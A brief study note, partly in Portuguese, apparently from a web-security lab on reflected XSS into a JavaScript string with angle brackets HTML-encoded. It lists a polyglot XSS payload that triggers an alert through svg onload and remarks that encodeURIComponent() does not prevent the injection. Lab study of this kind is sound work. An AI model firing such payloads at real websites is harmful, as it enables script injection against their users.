# Reflected XSS into a JavaScript string with angle brackets HTML encoded

faz o html enconde em <>

## Payload
`javascript:/*--></title></style></textarea></script></xmp>
<svg/onload='+/"`/+/onmouseover=1/+/[*/[]/+alert(42);//'>`

## encodeURlComponent()
O `encodeURIComponent()` apenas codifica a string para uso em URLs, mas:
Não previne execução de código durante a atribuição
É aplicado depois que o XSS já ocorreu
